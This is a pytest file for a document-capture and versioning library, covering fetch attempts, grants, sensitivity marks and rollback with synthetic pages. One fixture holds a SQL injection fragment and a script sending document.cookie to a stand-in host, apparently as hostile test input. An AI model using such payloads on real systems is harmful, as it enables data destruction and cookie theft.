"""The capture slice: fetch attempts, retained bytes, versions of a document, and publication claims.

Everything here is synthetic material written into a temporary home. No network, no model calls, no
real publisher content. The point of these tests is the asymmetry the module exists for: an attempt
is always recorded, and only genuine content is ever promoted.
"""
from __future__ import annotations

import hashlib
import os
import sqlite3
import stat
from datetime import datetime, timedelta, timezone

import pytest

from egxlab import contracts as C
from egxlab import library as L
from egxlab.config import load_settings
from egxlab.db.store import IdempotencyConflict, Store
from egxlab.newsdoc import capture as cap
from egxlab.newsdoc import export as X
from egxlab.newsdoc.records import AttemptOutcome, FetchAttempt, PublicationClaim, put_clocked
from tests.newsdelivery import chain_claim

CAIRO = timezone(timedelta(hours=2))  # Africa/Cairo offset on the capture date used below
T0 = datetime(2026, 11, 3, 9, 0, tzinfo=CAIRO)
URL = "https://example.invalid/bulletin/1"

PAGE_A = b"<html><body><h1>Q1 results</h1><p>Net profit was EGP 1,234 million.</p></body></html>"
PAGE_B = b"<html><body><h1>Q1 results (corrected)</h1><p>Net profit was EGP 1,254 million.</p></body></html>"
WAF_200 = (b"<html><head><title>Request Rejected</title></head><body>The requested URL was rejected by the web"
           b" application firewall. Please contact your administrator and quote the following support ID:"
           b" <b>987654321</b></body></html>")
SHELL = (b"<html><head><script>var ready = function () { return document.readyState; };</script>"
         b"<style>.spinner{animation:spin 1s linear infinite}</style></head><body>   </body></html>")
JSON_SHELL = b'{"meta":{"count":0},"data":[]}'
INJECTION = (b"<html><body><p>Net profit EGP 100'); DROP TABLE docs;--</p>"
             b"<script>fetch('https://example.invalid/steal?c='+document.cookie)</script></body></html>")


@pytest.fixture
def home(tmp_path):
    st = load_settings(None, home=tmp_path)
    s = Store.open(st.db_path)
    yield st, s
    s.close()


def _capture(st, s, body, *, url=URL, at=T0, responded=None, status=200, headers=None, key="egx-bulletin-1",
             claim=True, **kw):
    """Deliver one page the way a fetcher that has read the chain does.

    ``claim`` is the G2-1 contract in one word: a delivery that *revises* a document the record already holds has
    to say which version it revises, because no clock the delivery declares can establish that it is the later
    one (see ``tests/newsdelivery.chain_claim`` for the two cases that need no claim). The tests that need the
    refused shape pass ``claim=False`` and are then testing exactly the case the review found; a test that wants to
    name some other version, or the head as it stands at a later moment, passes ``expected_predecessor`` itself. A
    first delivery to a key has no head to name, so there is no claim to carry.
    """
    if headers is None:
        headers = {"content-type": "text/html"}   # what the bytes claim to be decides the retained extension
    kw.setdefault("retention_basis", "synthetic test material")
    kw.setdefault("granted_by", "synthetic test harness")
    if claim and "expected_predecessor" not in kw and kw.get("retain_bytes", True):
        kw["expected_predecessor"] = chain_claim(s, source_id="fixture:egx-beta", url=url,
                                                 requested_at=at, body=body, doc_key=key)
    return cap.capture(s, st, source_id="fixture:egx-beta", url=url, body=body, requested_at=at,
                       responded_at=responded if responded is not None else at + timedelta(seconds=2),
                       run_id=kw.pop("run_id", "run-1"), status=status, headers=headers, doc_key=key, **kw)


def _attempts(s):
    return s.query(FetchAttempt)


def _obs_count(s):
    return s.conn.execute("SELECT COUNT(*) AS n FROM observations").fetchone()["n"]


# --------------------------------------------------------------------- promotion is earned, not assumed
def test_real_content_becomes_one_attempt_one_observation_and_version_one(tmp_path):
    st = load_settings(None, home=tmp_path)
    s = Store.open(st.db_path)
    try:
        res = _capture(st, s, PAGE_A, published_at=T0 - timedelta(days=30))
        assert res.outcome is AttemptOutcome.CONTENT and res.valid_content
        assert res.attempt.observation_id and res.version.version == 1
        assert len(_attempts(s)) == 1 and _obs_count(s) == 1
        assert len(L.versions(s, "egx-bulletin-1")) == 1

        # the bytes we hold are exactly the bytes that arrived, stored read-only under their own hash
        stored = st.home / res.attempt.raw_relpath
        assert stored.read_bytes() == PAGE_A
        assert res.attempt.content_sha == hashlib.sha256(PAGE_A).hexdigest()
        assert not os.access(stored, os.W_OK)

        # the page's printed date is a claim: it reaches the observation, never the library's clocks
        obs = s.get_observation(res.attempt.observation_id)
        assert obs.published_at == T0 - timedelta(days=30)
        assert res.version.published_at is None
        assert res.version.available_at == res.version.recorded_at == res.attempt.responded_at
        assert res.attempt.attempt_id == FetchAttempt.make_id(source_id="fixture:egx-beta", url=URL,
                                                             requested_at=T0, content_sha=res.attempt.content_sha)
    finally:
        s.close()


def test_repeat_observation_appends_versions_and_a_revert_becomes_version_three(home):
    st, s = home
    v1 = _capture(st, s, PAGE_A).version
    v2 = _capture(st, s, PAGE_B, at=T0 + timedelta(hours=1), revision_reason="the source republished the page").version
    v3 = _capture(st, s, PAGE_A, at=T0 + timedelta(hours=2), revision_reason="the source reverted the page").version
    assert [v1.version, v2.version, v3.version] == [1, 2, 3]
    assert v2.supersedes == v1.version_id and v3.supersedes == v2.version_id
    assert v1.original_sha256 == v3.original_sha256 != v2.original_sha256
    assert v1.revision_reason is None and v2.revision_reason == "the source republished the page"
    assert [a.outcome for a in _attempts(s)] == [AttemptOutcome.CONTENT] * 3
    assert _obs_count(s) == 3 and len(L.versions(s, "egx-bulletin-1")) == 3
    # both originals are still on disk; nothing was replaced
    for sha in {v1.original_sha256, v2.original_sha256}:
        assert (st.home / "library" / "demo" / "originals").exists() and L.verify(s, st) == []


def test_identical_re_fetch_records_a_new_observation_without_adding_a_version(home):
    st, s = home
    first = _capture(st, s, PAGE_A)
    again = _capture(st, s, PAGE_A, at=T0 + timedelta(hours=5))
    assert again.outcome is AttemptOutcome.CONTENT
    assert again.version.version_id == first.version.version_id          # nothing new in the library
    assert again.attempt.attempt_id != first.attempt.attempt_id          # but the second look is not erased
    assert again.attempt.observation_id != first.attempt.observation_id
    assert len(_attempts(s)) == 2 and _obs_count(s) == 2 and len(L.versions(s, "egx-bulletin-1")) == 1


def test_a_revision_without_a_reason_is_kept_as_an_attempt_and_version_one_survives(home):
    st, s = home
    _capture(st, s, PAGE_A)
    blocked = _capture(st, s, PAGE_B, at=T0 + timedelta(hours=1))        # no revision_reason given
    assert not blocked.valid_content is False                            # it *is* content...
    assert blocked.version is None                                       # ...that we deliberately did not promote
    assert "already has version 1" in blocked.attempt.notes
    versions = L.versions(s, "egx-bulletin-1")
    assert [v.version for v in versions] == [1] and versions[0].original_sha256 == hashlib.sha256(PAGE_A).hexdigest()
    assert len(_attempts(s)) == 2                                        # the refused promotion is still evidence


def test_a_revision_granted_under_a_new_name_replaces_the_governing_grant(home):
    """A restatement's grant has to reach the permission rows, because the newest row decides retrieval.

    ``library.add_document`` writes a permission only while a document has none, so the second grant a
    caller states used to vanish: the revised document stayed governed by whoever allowed the *first*
    version, and ``library.eligible`` reads its uses off the newest row. Narrowing the grant to
    ``search`` at v2 therefore had to change what an assistant-context question is allowed to see.
    """
    st, s = home
    _capture(st, s, PAGE_A, granted_by="Alice, issuer IR officer, 2026-11-03",
             promote_uses=("search", "assistant_context"))
    v2 = _capture(st, s, PAGE_B, at=T0 + timedelta(hours=1), revision_reason="the source republished the page",
                  granted_by="Bob, new compliance lead, 2026-12-13", promote_uses=("search",))
    assert v2.version.version == 2
    perms = L.permissions(s, "egx-bulletin-1")
    assert [p.granted_by for p in perms] == ["Alice, issuer IR officer, 2026-11-03",
                                             "Bob, new compliance lead, 2026-12-13"]
    assert perms[-1].supersedes == perms[0].permission_id
    assert "governing grant" in v2.attempt.notes and "Bob, new compliance lead" in v2.attempt.notes, \
        "the attempt row names the grant that now governs retrieval for this document"
    cut = T0 + timedelta(hours=2)
    search, why_search = L.eligible(s, st, L.Scope(as_of=cut, use="search"))
    assistant, why_assistant = L.eligible(s, st, L.Scope(as_of=cut, use="assistant_context"))
    assert [v.doc_key for v in search] == ["egx-bulletin-1"]
    assert assistant == [] and why_assistant["NO_PERMISSION"] == 1, why_assistant


def test_a_revision_under_the_same_grant_records_no_duplicate_permission(home):
    """The correction must not turn every restatement into a new permission row: same grant, same rows.

    Without this, a page refetched and revised weekly under one standing grant accumulates a permission
    history that reads like a grant was renegotiated each time. The attempt row still carries the
    *governing* grant, because the note is what makes a retry byte-identical — see
    :func:`test_retrying_a_revision_that_changed_the_grant_changes_nothing`.
    """
    st, s = home
    _capture(st, s, PAGE_A, granted_by="Fatma, financial-sector analyst, 2026-11-03")
    v2 = _capture(st, s, PAGE_B, at=T0 + timedelta(hours=1), revision_reason="the source republished the page",
                  granted_by="Fatma, financial-sector analyst, 2026-11-03")
    assert v2.version.version == 2
    assert len(L.permissions(s, "egx-bulletin-1")) == 1
    assert "governing grant" in (v2.attempt.notes or "") and "retrieval was not widened" not in v2.attempt.notes
    v3 = _capture(st, s, PAGE_A, at=T0 + timedelta(hours=2), revision_reason="the source reverted the page",
                  granted_by="Fatma, financial-sector analyst, 2026-11-03")
    assert v3.version.version == 3 and len(L.permissions(s, "egx-bulletin-1")) == 1


# ------------------------------------------------------------- the grant a revision carries (N-01 repair)
ALICE = "Alice, issuer IR officer, 2026-11-03"
BOB = "Bob, new compliance lead, 2026-12-13"
BOTH = ("search", "assistant_context")


def _hold_write_lock(store):
    """Take the database's write lock from another connection, the way a second process would.

    No fault injection here: ``BEGIN IMMEDIATE`` plus a write really does make every later write on this
    handle wait and then fail, which is the condition the reviewer reproduced by hand. The busy timeout is
    shortened so the test measures the rollback rather than the wait.
    """
    store.conn.execute("PRAGMA busy_timeout=200")
    other = sqlite3.connect(store.path, isolation_level=None)
    other.execute("BEGIN IMMEDIATE")
    other.execute("CREATE TABLE _another_writer_holds_this (x)")
    return other


def _release_write_lock(other):
    other.execute("ROLLBACK")
    other.close()


def test_a_revision_that_cannot_record_its_grant_makes_no_version_at_all(home):
    """Finding 1: the version and its grant were two commits, so a locked write left v2 live under v1's grant.

    That is the dangerous direction — a document retrievable for a use its newest holder never got, with no
    row saying who exposed it. One transaction means one answer: either the revision and its grant are both
    on the record, or neither is, and the earlier version stays exactly as it was.
    """
    st, s = home
    v1 = _capture(st, s, PAGE_A, granted_by=ALICE, promote_uses=BOTH).version
    other = _hold_write_lock(s)
    try:
        with pytest.raises(cap.CaptureWriteError, match="nothing from it was committed"):
            _capture(st, s, PAGE_B, at=T0 + timedelta(hours=1), revision_reason="the source republished the page",
                     granted_by=BOB, promote_uses=("search",))
    finally:
        _release_write_lock(other)
    assert [v.version for v in L.versions(s, "egx-bulletin-1")] == [1], "no half-written revision"
    assert len(L.permissions(s, "egx-bulletin-1")) == 1
    held, _ = L.eligible(s, st, L.Scope(as_of=T0 + timedelta(hours=2), use="assistant_context"))
    assert [v.version_id for v in held] == [v1.version_id], "the revision is not retrievable under the old grant"
    assert len(_attempts(s)) == 1 and _obs_count(s) == 1, "the failed delivery wrote no attempt or observation either"


def test_a_failure_at_the_grant_write_rolls_the_revision_back_with_it(home, monkeypatch):
    """The exact shape of finding 1: the grant write breaks, after the version was already written.

    A real lock fails at ``BEGIN IMMEDIATE`` and proves nothing landed; this fault proves the other half —
    that a version written inside the transaction does not outlive its grant. Disclosed as a fault injected
    in the process running this test, not a storage condition reproduced from outside.
    """
    st, s = home
    _capture(st, s, PAGE_A, granted_by=ALICE, promote_uses=BOTH)

    def locked(*args, **kwargs):
        raise sqlite3.OperationalError("database is locked")

    monkeypatch.setattr(L, "set_permission", locked)
    with pytest.raises(cap.CaptureWriteError, match="nothing from it was committed"):
        _capture(st, s, PAGE_B, at=T0 + timedelta(hours=1), revision_reason="the source republished the page",
                 granted_by=BOB, promote_uses=("search",))
    assert [v.version for v in L.versions(s, "egx-bulletin-1")] == [1]
    assert len(_attempts(s)) == 1 and _obs_count(s) == 1 and len(L.permissions(s, "egx-bulletin-1")) == 1


def test_the_same_delivery_writes_once_when_the_store_is_writable_again(home):
    """Finding 3, the rollback half: a rolled-back delivery leaves nothing that a retry could collide with."""
    st, s = home
    _capture(st, s, PAGE_A, granted_by=ALICE, promote_uses=BOTH)
    other = _hold_write_lock(s)
    try:
        with pytest.raises(cap.CaptureWriteError):
            _capture(st, s, PAGE_B, at=T0 + timedelta(hours=1), revision_reason="the source republished the page",
                     granted_by=BOB, promote_uses=("search",))
    finally:
        _release_write_lock(other)
    made = _capture(st, s, PAGE_B, at=T0 + timedelta(hours=1), revision_reason="the source republished the page",
                    granted_by=BOB, promote_uses=("search",))
    assert made.version.version == 2
    assert [p.granted_by for p in L.permissions(s, "egx-bulletin-1")] == [ALICE, BOB]
    assert len(_attempts(s)) == 2 and _obs_count(s) == 2, "one row set for the delivery that landed"


def test_retrying_a_revision_that_changed_the_grant_changes_nothing(home):
    """Finding 3: the note used to describe the *act*, so the identical retry described a different act and lost.

    ``store.put`` is append-only: the same id with a different payload is an ``IdempotencyConflict``. A note
    that reads "grant recorded, replacing Alice" can only be written once, so a restart after success used
    to refuse the document forever. The note is now a reading of the state left on the record, which a retry
    reproduces exactly.
    """
    st, s = home
    _capture(st, s, PAGE_A, granted_by=ALICE, promote_uses=BOTH)
    made = _capture(st, s, PAGE_B, at=T0 + timedelta(hours=1), revision_reason="the source republished the page",
                    granted_by=BOB, promote_uses=("search",))
    retry = _capture(st, s, PAGE_B, at=T0 + timedelta(hours=1), revision_reason="the source republished the page",
                     granted_by=BOB, promote_uses=("search",))
    assert retry.attempt.attempt_id == made.attempt.attempt_id
    assert retry.attempt.notes == made.attempt.notes
    assert len(_attempts(s)) == 2 and len(L.permissions(s, "egx-bulletin-1")) == 2
    assert len(L.versions(s, "egx-bulletin-1")) == 2 and _obs_count(s) == 2


def test_a_replay_of_held_bytes_changes_no_grant_at_any_version(home):
    """Finding 2: the check was ``version > 1``, not ``a version was made`` — so a re-fetch could move the grant.

    A delivery of bytes the library already holds makes no version, so it has no business restating who may
    use the document. The grant it names is reported, not applied.
    """
    st, s = home
    _capture(st, s, PAGE_A, granted_by=ALICE, promote_uses=BOTH)
    _capture(st, s, PAGE_B, at=T0 + timedelta(hours=1), revision_reason="the source republished the page",
             granted_by=BOB, promote_uses=("search",))
    again = _capture(st, s, PAGE_B, at=T0 + timedelta(hours=5), granted_by="Zoe, who nobody asked")
    assert again.version.version == 2 and len(L.versions(s, "egx-bulletin-1")) == 2
    perms = L.permissions(s, "egx-bulletin-1")
    assert len(perms) == 2 and perms[-1].granted_by == BOB, "the replay wrote no permission row"
    assert "made no version" in again.attempt.notes and "Zoe" in again.attempt.notes
    held, _ = L.eligible(s, st, L.Scope(as_of=T0 + timedelta(hours=6), use="search"))
    assert [v.version for v in held] == [2]


def test_a_replay_under_a_different_stated_grant_says_it_recorded_nothing(home):
    """The version-1 half of the same defect: an identical re-fetch used to drop a new grant silently."""
    st, s = home
    _capture(st, s, PAGE_A, granted_by=ALICE, promote_uses=("search",))
    again = _capture(st, s, PAGE_A, at=T0 + timedelta(hours=3), granted_by="Mona, claims a wider grant",
                    promote_uses=BOTH)
    assert again.version.version == 1
    assert len(L.permissions(s, "egx-bulletin-1")) == 1
    assert "nothing was recorded" in again.attempt.notes and "assistant_context" in again.attempt.notes, \
        "the attempt row says what was asked for and what was not done with it"
    blocked, why = L.eligible(s, st, L.Scope(as_of=T0 + timedelta(hours=4), use="assistant_context"))
    assert blocked == [] and why["NO_PERMISSION"] == 1, "a replay cannot hand the assistant a document Alice never gave it"


def test_a_restatement_cannot_reopen_a_document_the_owner_withdrew(home):
    """Owner policy: a withdrawal stays in force until the owner lifts it — a restatement is not a lifting."""
    st, s = home
    _capture(st, s, PAGE_A, granted_by=ALICE, promote_uses=BOTH)
    L.set_permission(s, "egx-bulletin-1", uses=[], granted_by=ALICE,
                     basis="withdrawn at the issuer's request", now=T0 + timedelta(minutes=30))
    out = _capture(st, s, PAGE_B, at=T0 + timedelta(hours=1), revision_reason="the source republished the page",
                   granted_by=BOB, promote_uses=BOTH)
    assert out.version.version == 2, "the bytes are still held: the correction is to access, not to retention"
    perms = L.permissions(s, "egx-bulletin-1")
    assert len(perms) == 2 and perms[-1].uses == []
    assert "grants no use at all" in out.attempt.notes
    for use in ("search", "assistant_context"):
        held, why = L.eligible(s, st, L.Scope(as_of=T0 + timedelta(hours=2), use=use))
        assert held == [] and why["NO_PERMISSION"] == 1, use


def test_a_stated_grant_cannot_widen_what_retrieval_may_do(home):
    """Owner policy: routine capture and restatements cannot widen access — only the owner's own record can."""
    st, s = home
    _capture(st, s, PAGE_A, granted_by=ALICE, promote_uses=("search",))
    out = _capture(st, s, PAGE_B, at=T0 + timedelta(hours=1), revision_reason="the source republished the page",
                   granted_by=BOB, promote_uses=BOTH)
    assert out.version.version == 2
    assert len(L.permissions(s, "egx-bulletin-1")) == 1, "nothing was recorded, because what was stated is not allowed"
    assert "retrieval was not widened" in out.attempt.notes
    blocked, why = L.eligible(s, st, L.Scope(as_of=T0 + timedelta(hours=2), use="assistant_context"))
    assert blocked == [] and why["NO_PERMISSION"] == 1
    # and the refusal is not retroactive magic either: the search grant the owner already gave still works
    held, _ = L.eligible(s, st, L.Scope(as_of=T0 + timedelta(hours=2), use="search"))
    assert [v.version for v in held] == [2]


def test_an_unstated_grant_carries_forward_rather_than_defaulting_to_search(home):
    """Should-fix 7: a restatement that names no uses used to narrow every document to ``search``.

    A weekly re-fetch under a standing two-use grant silently took the assistant's document away. An absent
    answer is now read as the same answer as the row on the record, so capture cannot narrow by silence.
    """
    st, s = home
    _capture(st, s, PAGE_A, granted_by=ALICE, promote_uses=BOTH)
    out = _capture(st, s, PAGE_B, at=T0 + timedelta(hours=1), revision_reason="the source republished the page",
                   granted_by=ALICE)
    assert out.version.version == 2 and len(L.permissions(s, "egx-bulletin-1")) == 1
    held, _ = L.eligible(s, st, L.Scope(as_of=T0 + timedelta(hours=2), use="assistant_context"))
    assert [v.version for v in held] == [2], "the standing grant still covers the assistant"


def test_a_routine_restatement_cannot_reset_a_restricted_mark(home):
    """Should-fix 5: capture never passed a sensitivity, so every restatement re-marked the document normal."""
    st, s = home
    _, path = L.keep_bytes(st, PAGE_A, extension=".html")
    L.add_document(s, st, path, doc_key="egx-bulletin-1", source="https://example.invalid/bulletin/1",
                   granted_by=ALICE, basis="restricted at the issuer's request", sensitivity="restricted",
                   uses=["search"], now=T0)
    out = _capture(st, s, PAGE_B, at=T0 + timedelta(hours=1), revision_reason="the source republished the page",
                   granted_by=ALICE, promote_uses=("search",))
    assert out.version.version == 2
    assert out.version.sensitivity == "restricted", "a restatement inherits the mark; it does not clear it"
    blocked, why = L.eligible(s, st, L.Scope(as_of=T0 + timedelta(hours=2), use="search"))
    assert blocked == [] and why["RESTRICTED"] == 1
    # a restatement may still tighten a mark, which is the direction that cannot leak anything
    tighter = _capture(st, s, PAGE_A, at=T0 + timedelta(hours=3), revision_reason="held back at the issuer's request",
                       granted_by=ALICE, promote_uses=("search",), sensitivity="holdout")
    assert tighter.version.sensitivity == "holdout"


def test_an_unknown_use_is_refused_before_it_can_withdraw_anything(home):
    """The library filters unknown uses away, so a typo used to arrive as a withdrawal rather than an error."""
    st, s = home
    _capture(st, s, PAGE_A, granted_by=ALICE, promote_uses=("search",))
    with pytest.raises(ValueError, match="unknown use"):
        _capture(st, s, PAGE_B, at=T0 + timedelta(hours=1), revision_reason="the source republished the page",
                 granted_by=ALICE, promote_uses=("search", "assistant"))
    assert len(L.versions(s, "egx-bulletin-1")) == 1 and len(L.permissions(s, "egx-bulletin-1")) == 1
    assert len(_attempts(s)) == 1 and _obs_count(s) == 1
    held, _ = L.eligible(s, st, L.Scope(as_of=T0 + timedelta(hours=2), use="search"))
    assert [v.version for v in held] == [1], "the document is still where the owner left it"


def test_the_truncated_name_on_the_row_is_what_a_retry_is_compared_to(home):
    """Should-fix 8: the comparison used the untruncated string, so a long name never matched its own row.

    ``library._put_permission`` stores ``granted_by[:120]`` and ``basis[:300]``; comparing the caller's full
    string against that row found a difference every time and appended a new permission row per delivery.
    """
    st, s = home
    long_name = "Amine, " + "group financial control, " * 20          # past the library's 120-character field
    first = _capture(st, s, PAGE_A, granted_by=long_name, promote_uses=("search",))
    assert first.version.version == 1 and len(L.permissions(s, "egx-bulletin-1")) == 1
    again = _capture(st, s, PAGE_B, at=T0 + timedelta(hours=1), revision_reason="the source republished the page",
                     granted_by=long_name, promote_uses=("search",))
    assert again.version.version == 2
    perms = L.permissions(s, "egx-bulletin-1")
    assert len(perms) == 1, f"one grant, one row: {[p.granted_by[:40] for p in perms]}"


def test_an_unstated_basis_keeps_the_basis_on_the_record(home):
    """Should-fix 8, second half: capture's ``"unspecified"`` default used to overwrite a stated licence."""
    st, s = home
    _capture(st, s, PAGE_A, granted_by=ALICE, retention_basis="licence 12, search only", promote_uses=("search",))
    out = _capture(st, s, PAGE_B, at=T0 + timedelta(hours=1), revision_reason="the source republished the page",
                   granted_by=ALICE, retention_basis="unspecified")
    assert len(L.permissions(s, "egx-bulletin-1")) == 1
    assert L.permissions(s, "egx-bulletin-1")[0].basis == "licence 12, search only"
    assert "licence 12, search only" in out.attempt.notes, "the note quotes the basis on the record, not the default"


# ------------------------------------------------- the grant that authorises nothing (blocker 1, Claude 9f154c9)
def test_a_revision_for_a_use_the_standing_grant_never_allowed_is_never_registered(home):
    """A revision stated for one use the record does not allow used to arrive readable for a use it never named.

    ``_decide_grant`` intersected the stated uses with the grant and handed the empty result on: the version was
    still created, and because the library's grant is a document-level row, the new revision came back for
    ``search`` — a use this delivery never asked for and no owner ever joined to these bytes. Registering nothing
    is the only in-scope reading of "the revision must remain inaccessible for both uses": the bytes and the
    observation stay held, and the attempt row says why the document did not move.
    """
    st, s = home
    v1 = _capture(st, s, PAGE_A, granted_by=ALICE, promote_uses=("search",)).version
    out = _capture(st, s, PAGE_B, at=T0 + timedelta(hours=1), revision_reason="the source republished the page",
                   granted_by=BOB, promote_uses=("assistant_context",))
    assert out.version is None, "an empty intersection makes no revision"
    assert [v.version for v in L.versions(s, "egx-bulletin-1")] == [1]
    assert [p.uses for p in L.permissions(s, "egx-bulletin-1")] == [["search"]], "no grant was written for a use refused"
    assert len(_attempts(s)) == 2 and _obs_count(s) == 2, "the delivery is evidence even though the document did not move"
    assert out.grant_declined and "share nothing" in out.attempt.notes and "assistant_context" in out.attempt.notes
    held_search, _ = L.eligible(s, st, L.Scope(as_of=T0 + timedelta(hours=2), use="search"))
    assert [v.version for v in held_search] == [1], "the refused revision is not readable for search either"
    held_assistant, why = L.eligible(s, st, L.Scope(as_of=T0 + timedelta(hours=2), use="assistant_context"))
    assert held_assistant == [] and why["NO_PERMISSION"] == 1, why


def test_a_revision_offered_for_no_use_at_all_is_refused_against_a_standing_grant(home):
    """The same arithmetic with an empty stated list: intersecting nothing with something is still nothing."""
    st, s = home
    _capture(st, s, PAGE_A, granted_by=ALICE, promote_uses=("search",))
    out = _capture(st, s, PAGE_B, at=T0 + timedelta(hours=1), revision_reason="the source republished the page",
                   granted_by=BOB, promote_uses=())
    assert out.version is None and [v.version for v in L.versions(s, "egx-bulletin-1")] == [1]
    assert "share nothing" in out.attempt.notes


def test_a_first_delivery_that_states_no_uses_registers_an_inaccessible_document(home):
    """With no grant on the record there is nothing to intersect: the empty list is taken as stated, and it holds.

    This is the direction that cannot leak — the document arrives governed by a row that names no use — so it is
    reported as held rather than refused. Per-revision inaccessibility is the governed ``library.py`` question.
    """
    st, s = home
    out = _capture(st, s, PAGE_A, granted_by=ALICE, promote_uses=())
    assert out.version is not None and out.version.version == 1
    assert [p.uses for p in L.permissions(s, "egx-bulletin-1")] == [[]]
    for use in ("search", "assistant_context"):
        held, why = L.eligible(s, st, L.Scope(as_of=T0 + timedelta(hours=1), use=use))
        assert held == [] and why["NO_PERMISSION"] == 1, use


# --------------------------------------------- the mark that arrived as nothing (blocker 2, Claude 9f154c9)
def test_a_mark_spelt_with_the_wrong_case_or_a_stray_space_is_the_mark_it_names(home):
    """``"Restricted"`` and ``"holdout "`` matched no mark, so the stated answer was dropped and the document stayed normal."""
    st, s = home
    out = _capture(st, s, PAGE_A, granted_by=ALICE, sensitivity="Restricted")
    assert out.version.sensitivity == "restricted", "the mark the caller stated is the mark on the record"
    tighter = _capture(st, s, PAGE_B, at=T0 + timedelta(hours=1), revision_reason="held back at the issuer's request",
                       granted_by=ALICE, sensitivity="holdout ")
    assert tighter.version.sensitivity == "holdout"
    blocked, why = L.eligible(s, st, L.Scope(as_of=T0 + timedelta(hours=2), use="search"))
    assert blocked == [] and why["HOLDOUT"] == 1


@pytest.mark.parametrize("stated", ["confidential", "re stricted", "internal-only", ""],
                         ids=["unknown-word", "unknown-internal-space", "unknown-hyphenated", "blank"])
def test_an_unrecognised_mark_is_refused_before_anything_is_written(home, stated):
    """A mark this system cannot name is not a mark: refusing the call is the only reading that cannot downgrade.

    Folding case and surrounding space is courtesy — ``"Restricted"`` and ``"holdout "`` name a real mark (the
    test above). A value that names none is not a spelling problem to guess through: the library scale is
    ``normal``/``restricted``/``holdout``, and the one default that would make this call succeed is the silent
    ``normal`` that leaked the page.
    """
    st, s = home
    _capture(st, s, PAGE_A, granted_by=ALICE)
    with pytest.raises(ValueError, match="sensitivity"):
        _capture(st, s, PAGE_B, at=T0 + timedelta(hours=1), revision_reason="the source republished the page",
                 granted_by=ALICE, sensitivity=stated)
    assert [v.version for v in L.versions(s, "egx-bulletin-1")] == [1], "the bad call registered no revision"
    assert len(L.permissions(s, "egx-bulletin-1")) == 1
    assert len(_attempts(s)) == 1 and _obs_count(s) == 1, "a refused call leaves no attempt row either"


def test_a_normalised_mark_still_cannot_reset_a_stricter_one(home):
    """Normalising the spelling must not turn a loose statement into a lifting of the standing mark."""
    st, s = home
    _capture(st, s, PAGE_A, granted_by=ALICE, sensitivity="holdout")
    out = _capture(st, s, PAGE_B, at=T0 + timedelta(hours=1), revision_reason="the source republished the page",
                   granted_by=ALICE, sensitivity="Restricted")
    assert out.version.sensitivity == "holdout"
    assert "was not reset" in out.attempt.notes


# ------------------------------------------ the retry that rewrote history (blocker 3, Claude 9f154c9)
def test_a_stale_retry_of_an_older_delivery_adds_no_version_after_a_newer_one(home):
    """The attempt row is the delivery's identity, so it has to be read before the library is touched.

    Reading it after ``add_document`` meant a late-arriving retry of the v2 delivery re-registered the v2 bytes as
    a fourth version — the document moving backwards on the strength of an old clock — and then collided with its
    own attempt row. The retry now resolves to what that delivery did, and the library does not move.
    """
    st, s = home
    _capture(st, s, PAGE_A, granted_by=ALICE, promote_uses=BOTH)
    at_v2 = T0 + timedelta(hours=1)
    made = _capture(st, s, PAGE_B, at=at_v2, revision_reason="the source republished the page",
                    granted_by=BOB, promote_uses=("search",))
    _capture(st, s, PAGE_A, at=T0 + timedelta(hours=2), revision_reason="the source reverted the page",
             granted_by=BOB, promote_uses=("search",))
    retry = _capture(st, s, PAGE_B, at=at_v2, revision_reason="the source republished the page",
                     granted_by=BOB, promote_uses=("search",))
    assert retry.resolved_from_record is True
    assert retry.attempt.attempt_id == made.attempt.attempt_id
    assert retry.version.version == 2, "the retry reports the version that delivery actually made"
    assert [v.version for v in L.versions(s, "egx-bulletin-1")] == [1, 2, 3], "a late retry adds no fourth version"
    assert len(L.permissions(s, "egx-bulletin-1")) == 2
    assert len(_attempts(s)) == 3 and _obs_count(s) == 3


def test_a_restart_under_a_new_run_id_resolves_to_the_recorded_outcome(home):
    """``attempt_id`` names the delivery, not the run that carried it: a restart is the same delivery."""
    st, s = home
    made = _capture(st, s, PAGE_A, granted_by=ALICE, promote_uses=BOTH)
    again = _capture(st, s, PAGE_A, granted_by=ALICE, promote_uses=BOTH, run_id="run-2")
    assert again.resolved_from_record is True
    assert again.attempt.attempt_id == made.attempt.attempt_id
    assert again.attempt.run_id == "run-1", "the recorded row keeps the run that wrote it; nothing is edited"
    assert len(_attempts(s)) == 1 and _obs_count(s) == 1
    assert len(L.versions(s, "egx-bulletin-1")) == 1 and len(L.permissions(s, "egx-bulletin-1")) == 1


def test_a_retry_after_the_owner_withdrew_access_reopens_nothing(home):
    """Retry coverage the review asked to keep: a withdrawal must survive the delivery that arrived under it.

    The retry resolves from the record, so it cannot restate a use the owner took away, cannot add a permission
    row, and cannot make the revised bytes readable for either use.
    """
    st, s = home
    _capture(st, s, PAGE_A, granted_by=ALICE, promote_uses=BOTH)
    L.set_permission(s, "egx-bulletin-1", uses=[], granted_by=ALICE, basis="withdrawn at the issuer's request",
                     now=T0 + timedelta(minutes=30))
    made = _capture(st, s, PAGE_B, at=T0 + timedelta(hours=1), revision_reason="the source republished the page",
                    granted_by=BOB, promote_uses=BOTH)
    assert made.version.version == 2, "the bytes are still held: the correction is to access, not to retention"
    retry = _capture(st, s, PAGE_B, at=T0 + timedelta(hours=1), revision_reason="the source republished the page",
                     granted_by=BOB, promote_uses=BOTH)
    assert retry.resolved_from_record is True
    perms = L.permissions(s, "egx-bulletin-1")
    assert len(perms) == 2 and perms[-1].uses == []
    assert len(L.versions(s, "egx-bulletin-1")) == 2
    for use in ("search", "assistant_context"):
        held, why = L.eligible(s, st, L.Scope(as_of=T0 + timedelta(hours=3), use=use))
        assert held == [] and why["NO_PERMISSION"] == 1, use


def test_a_retry_of_a_delivery_the_rollback_undid_still_makes_the_revision(home):
    """The other half of the same change: resolving reads the *committed* record, and a rollback left none."""
    st, s = home
    _capture(st, s, PAGE_A, granted_by=ALICE, promote_uses=BOTH)
    other = _hold_write_lock(s)
    try:
        with pytest.raises(cap.CaptureWriteError, match="nothing from it was committed"):
            _capture(st, s, PAGE_B, at=T0 + timedelta(hours=1), revision_reason="the source republished the page",
                     granted_by=BOB, promote_uses=("search",))
    finally:
        _release_write_lock(other)
    made = _capture(st, s, PAGE_B, at=T0 + timedelta(hours=1), revision_reason="the source republished the page",
                    granted_by=BOB, promote_uses=("search",))
    assert made.resolved_from_record is False and made.version.version == 2
    assert len(_attempts(s)) == 2 and [p.granted_by for p in L.permissions(s, "egx-bulletin-1")] == [ALICE, BOB]


def test_a_basis_longer_than_the_library_field_matches_its_own_row(home):
    """``_put_permission`` stores ``basis.strip()[:300]``; comparing the untruncated string never matched, so every
